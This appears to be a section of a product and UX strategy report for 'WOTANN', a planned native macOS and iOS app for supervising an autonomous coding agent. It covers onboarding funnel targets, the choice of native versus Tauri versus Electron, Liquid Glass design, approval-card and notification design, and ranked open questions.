**Targets to instrument [CONFIRMED benchmarks]:** Phase-1+2 (first magic moment) **45–55%**; onboarding checklist **5–8 items, first pre-checked** (Zeigarnik); guided tour **≤3 steps**; TTFV **<5 min** (median + p75); **measure each gate as a discrete funnel step** (Setup Completion Rate per step).

> **WOTANN funnel implication.** **[P0] Default to subscription-OAuth; demote BYO key to "Advanced"** (gate 4: 48%→90%, the single highest-leverage move). **[P0] Reorder so the verify+approve magic moment fires after auth but BEFORE phone pairing + push** (~30× full-activation improvement vs naive). **[P0] Engineer around OAuth fragility** (proactive + singleton-serialized refresh + phone-push re-auth) — a ship-blocker for the daemon. **[P1] Live-poll TCC + auto-relaunch at the worst gate; pre-empt the "Background item" scare; TCC-decay self-healing as a live moat demo; QR-pair riding the desktop session; folder-authorize as the first taint boundary.**

---

# PART G — THE DESKTOP STACK & CROSS-SURFACE SHAPE (what delivers the premium feel)

The stack decision (native vs Tauri vs Electron) and the Liquid-Glass recipe — because "premium feel" is a UX deliverable, and the stack determines whether the diff scrolls at 120 Hz. (Provable-locality as a *trust* claim → TECHNOLOGY Part J5; here it is the *UX indicator*.)

## G1. Native (SwiftUI/AppKit) vs Tauri vs Electron [REPORTED, vendor-bench caveats]

| | Bundle | Idle RAM | Cold start |
|---|---|---|---|
| Electron | 80–200 MB | 200–300 MB | 1–2 s |
| Tauri (system WebView + Rust) | 2–10 MB | 30–50 MB | <0.5 s |
| Native SwiftUI | ~3 MB | ~15 MB (menu-bar util) | ~0.3 s |

**Caveats that change the decision [CONFIRMED — maintainer threads]:** Tauri's RAM win **narrows under load** (WebKit can use >90 MB more for web apps); **Tauri WKWebView scroll jank is real** — documented **micro-lag locked to 60 Hz on a 120 Hz/ProMotion display** while Safari/Chrome render at 120 Hz ([tauri #8436](https://github.com/orgs/tauri-apps/discussions/8436)). **For a diff-heavy cockpit this is the exact risk surface.** **Monaco** (web-worker virtualization, built-in diff editor, 5–10 MB) survives large diffs better than **CodeMirror 6** (main-thread highlighting compounds WKWebView jank). The whole field is Electron (Cursor/Antigravity = VS Code/Electron; Claude/Codex desktop reportedly Electron — *not* first-party-confirmed → open questions).

**Premium feel — native wins decisively on macOS [REPORTED, strongly corroborated]:** buttery 120 Hz scroll, Metal GPU, "10–20× less power than an Electron editor," no GC pauses, and "feels like macOS." The 2026 differentiator is **Liquid Glass** (macOS Tahoe / macOS 26): "apps that feel right on Tahoe are built from scratch for it… cross-platform Electron apps can't follow."

## G2. The Liquid-Glass premium recipe (actionable) [CONFIRMED — Apple docs + WWDC25]

([WWDC25 #323](https://developer.apple.com/videos/play/wwdc2025/323/)) Build in **SwiftUI + Xcode 26** → standard controls adopt Liquid Glass for free. **Audit & remove old background colors** behind toolbars/sheets ("hardcoded backgrounds immediately make an app look dated"). **Three-column `NavigationSplitView`** (glass sidebar, content at base layer, glass inspector tied to selection). **Glass ONLY on the floating navigation layer — never on content or dense text** (the rule that separates polished from amateur). Multiple glass elements **must** share a `GlassEffectContainer` ("glass can't sample glass"); `glassEffectID` for morphing. **Tint = meaning** (system accent, never a hardcoded brand color on standard controls). **Monospaced system font for code.** **"Mac-assed" non-negotiables:** full menu bar, deep keyboard shortcuts, multi-window, context menus everywhere, hover/tooltip states. **The honest cost [REPORTED]:** dense list/column UI in pure SwiftUI "isn't there yet" — drop to **AppKit via `NSViewRepresentable`** for Finder-style columns / deep vibrancy.

## G3. The provably-local trust indicator — native's structural advantage [CONFIRMED]

On macOS, **a sandboxed app *without* network entitlements genuinely cannot transmit data off the machine — the OS enforces it, not policy** ([Apple Hardened Runtime](https://developer.apple.com/documentation/security/hardened-runtime)). A native WOTANN can ship a **menu-bar "nothing-left-this-machine" indicator** backed by real, inspectable entitlements (App Sandbox + Hardened Runtime + Notarization), grouped by capability category — the [App Trust Preview](https://apptrustpreview.com/) model. **This is impossible to claim credibly in Electron/Tauri** (murkier entitlement story). For a tool whose premise is "an autonomous agent on YOUR machine with YOUR subscriptions," **this provable-locality is a UX trust indicator only native can fully deliver** (and a compliance asset → TECHNOLOGY Part J5).

## G4. Cross-surface shape [CONFIRMED + REPORTED]

Omnara (Desktop + Web + Mobile + **Watch** + Vision) and CodeAgent ("supervision layer… follows you across devices") prove the market wants this. **WOTANN's right shape: premium native macOS cockpit + truly-novel iOS app + Apple Watch quick-replies** ("approve from your wrist" — Omnara has it; Anthropic/OpenAI don't). The **Watch is a cheap, high-signal differentiator.** *(Watch approval depth — full diff-review vs canned replies — is constrained by watchOS notification-action limits and unconfirmed → open questions.)*

> **WOTANN stack implication.** **macOS-first native SwiftUI + AppKit bridges** is the only path delivering all four of: (1) 120 Hz buttery diff scroll, (2) Liquid-Glass feel rivals "can't follow," (3) the **provably-local trust indicator**, (4) lowest power/RAM for an always-on supervision cockpit. Cost: macOS-only + building dense diff/list UI partly in AppKit. **Tauri is the fallback only if cross-platform is mandated day one — and then prototype the large-diff view in WKWebView (with Monaco's diff editor) before committing, because the 120 Hz cap is the exact diff-heavy risk.**

---

# PART H — THE SHARPEST WOTANN UX MOVES (this cluster) & REMAINING OPEN QUESTIONS

## H1. The sharpest UX moves (ranked by leverage)

1. **The approval card IS the product — build the verify-for-me card no one ships.** Smart-grouped diff (Devin) + teammate-style rationale + blast-radius/taint badge + verification receipt (Replit replay / test result) + **multi-model judge verdict** + **Approve / Reject / Steer-with-free-text** (fixing Happy's raw-JSON failure). Put it on the session list for batch triage (CC Pocket). The five card differentiators (Time-Sensitive triage, biometric ceremony, hash-pinned approval, multi-model verdict, verify-for-me receipt) are each **demoable in 10 seconds against Remote Control.**
2. **Map every notification to a risk tier → iOS interruption level** (Passive/Active/**Time-Sensitive**/**Critical+biometric**) + a **Focus filter** for Work-vs-Sleep. The single highest-leverage iOS-native edge, and it's free — Anthropic demonstrably doesn't use Time-Sensitive.
3. **Make verification a *receipt*, not a *prompt* — async, default-on, non-blocking, evaluative-AI framing.** This defuses the verification tax (Buçinca: the friction that helps most is liked least) and makes the safe path *feel faster* than competitors' blocking flows. **NO global "disable verification" toggle** (the Antigravity-Turbo footgun) — ship a scoped/expiring/deny-list-protected fast path with async verification still running.
4. **Default to subscription-OAuth + reorder the funnel so the magic moment fires before phone-pairing/push** (~30× full-activation improvement; the make-or-break product-launch lane every other report skipped). Engineer around OAuth fragility with singleton-serialized refresh + phone-push re-auth.
5. **Own the iOS *trust* surface, not "supervision-only":** the biometric approval ceremony (Face ID *is* the cryptographic signature), `LiveActivityIntent` lock-screen approve/deny, the multi-model-judge verdict + verify-by-reproduction evidence viewer. iOS cannot drive other apps (hard ceiling → TECHNOLOGY Part H); its novel role is the cryptographic trust + supervision cockpit.
6. **Per-hunk accept/reject is sacred; add the two diff lanes + review order nobody ships:** quarantine assumption-edits ("Asked-for" vs "Agent assumed"), recommended review order ("why review this first," security-sinks first), last-turn-default, inline verification proof, worktree hygiene.
7. **Two desktop panes nobody ships: a standing permissions console (UI == enforcement, one source of truth) and an out-of-process always-on kill** reachable from desktop *and* locked phone. Anchor with the **provably-local "nothing-left-this-machine" menu-bar indicator** only native can credibly ship.
8. **Native SwiftUI + AppKit on macOS, Liquid-Glass on the floating layer only, "Mac-assed" non-negotiables** — the only stack delivering 120 Hz diff scroll + premium feel + provable locality + lowest always-on power. Add **Apple Watch quick-replies** as the cheap cross-surface differentiator.
9. **The Live Activity is a glanceable status ribbon, never fake buttons** (Apple's load-bearing HIG rule); push-to-start so it appears app-closed; actions live in Time-Sensitive notifications + the app.
10. **Turn the macOS permission funnel into a moat demo:** live-poll TCC + auto-relaunch at the worst gate, pre-empt the "Background item" scare as a trust signal, and surface TCC-decay self-healing as a phone-push ("permission lost, tap to fix") that *demonstrates* the supervision moat.

## H2. Remaining open questions (UX/product, ranked by impact on the build)

1. **In-flight approval durability on network loss** — neither OpenAI nor Anthropic documents what happens to a pending approval if the phone drops signal mid-decision (Axios flagged it; no vendor answer). The UX of "your laptop slept / you lost signal mid-approval" is the question every competitor dodges and WOTANN must answer (durable, state-managed interrupts; opt-in cloud session migration). **Needs first-party WOTANN testing.**
2. **Whether the destructive-approval *action* can fire from a locked Live Activity / notification without a fresh Face ID step** — `authenticationRequired` only ensures *unlocked*, not a fresh biometric; `LiveActivityIntent` runs in background and won't foreground via deep link; there's a known post-push button bug. **Whether "approve `rm -rf` from the lock screen" can be both one-tap-fast AND biometric-safe needs on-device testing.** `NSSupportsLiveActivitiesFrequentUpdates` sustaining a 10+/hr approval feed without throttling is **undocumented — instrument Console.app "Budget" on a physical device** (matches the real-device rule).
3. **Codex mobile granular permissions** — unclear whether Codex mobile offers per-capability tiers like Dispatch's files/browser/mouse split, or only a single approve/reject. Preview docs are thin. (Affects how far ahead WOTANN's taint-aware tiers actually are.)
4. **Apple Watch approval depth** — Omnara advertises "notifications + quick replies" on Watch but whether **full diff-review** or only **canned replies** is possible is unconfirmed; likely constrained by watchOS notification-action limits. Determines how much of the trust surface the Watch can carry.
5. **Tri-modal-disagreement / provenance-card false-positive rate on real apps** — legitimate UIs *do* diverge across DOM/AX/screenshot; if the taint card cries wolf, it manufactures the exact approval fatigue it's meant to prevent. **No benchmark exists — WOTANN must build the eval corpus** (cross-ref TECHNOLOGY Part F3 / K open questions). The UX consequence is the whole ballgame: a high-FP trust card is worse than none.
6. **Whether subscription-OAuth is contractually permitted** for a standalone third-party desktop app driving it programmatically (Anthropic/OpenAI) — a **potentially fatal dependency** for the OAuth-default funnel. CC Pocket already retreated to API-key-only; Anthropic "increasingly revokes refresh tokens for third-party usage." **Verify directly before betting the funnel on OAuth** (cross-ref TECHNOLOGY Part K, BUSINESS/LEGAL).
7. **iOS App Store review risk for the supervision app itself** — whether Apple permits an app whose primary function is remote-controlling/approving an agent on a Mac (recall QB#20: a plist capability must have backing code). The novel stack (Live Activities, LocalAuthentication, actionable push, local network) is low-risk per-capability (→ TECHNOLOGY Part H3), but the *gestalt* "control your Mac's agent" framing is untested in review.
8. **Hard primary-source drop-off % at the Screen Recording prompt specifically** — all macOS-permission sources are how-to/troubleshooting, not funnel analytics; the 40–55% naive retention is *extrapolated* from "relaunch confusion = 90% of issues" + permission-prompt analogies. **Needs WOTANN's own instrumentation.** The 80–95% "Get Started" drop and 8–15% dev-tool conversion are vendor-blog figures (citing Postman) — directional, not peer-reviewed.
9. **Exact iOS Local-Network permission allow-rate** — denying it *blocks* QR-network pairing, but no quantified opt-in % exists; worth A/B-testing the explainer copy. (BLE pairing via AccessorySetupKit avoids the prompt but has no OOB API on iOS — a real architectural tradeoff for the pairing mechanism.)
10. **Antigravity Manager exact visual spec** — antigravity.google/docs is fully JS-rendered; the agent-card layout, status semantics, and recording-player chrome are reconstructed from blog/codelab/hands-on, **not** confirmed first-party. Would need a browser-rendered capture to verify [REPORTED-only].
11. **Claude/Codex desktop framework** — strongly implied Electron by reviewers, but **no explicit first-party confirmation** of Electron vs native. Affects how much of a premium-feel edge native WOTANN actually has over the incumbents (vs only over the Expo/web indie pack).
12. **No independent mobile-retention or approval-accuracy data exists for the category** — all install/usage numbers (Omnara "20,000+ builders," Codex "4M weekly," Happy 10k+ Android) are vendor/store self-reported; there is no benchmark for how often users actually read vs rubber-stamp a mobile approval, which is the metric WOTANN's whole trust thesis turns on.

---

*Compiled 2026-05-31. UX section synthesizes the mobile-ux + desktop-ux clusters and the UX-facing halves of the gap reports (ios-computer-use-feasibility, verification-tax-latency-and-product-tradeoff, direct-local-cockpit-competitor-teardowns, onboarding-activation-funnel, multi-model-judging-correlated-failure, taint-tracking-engine-buildability, relay-architecture-build-spec). Technical-substrate depth (perception, relay crypto, taint-engine internals, adversarial sandbox, verification science, the hard iOS ceiling, the cross-shape competitor threat ranking, and the economics/legal hard constraints) lives in the sibling TECHNOLOGY.md (Parts A–K); this section cross-references rather than restates. Confidence flags, dates, numbers, product names, and URLs preserved verbatim from source.*
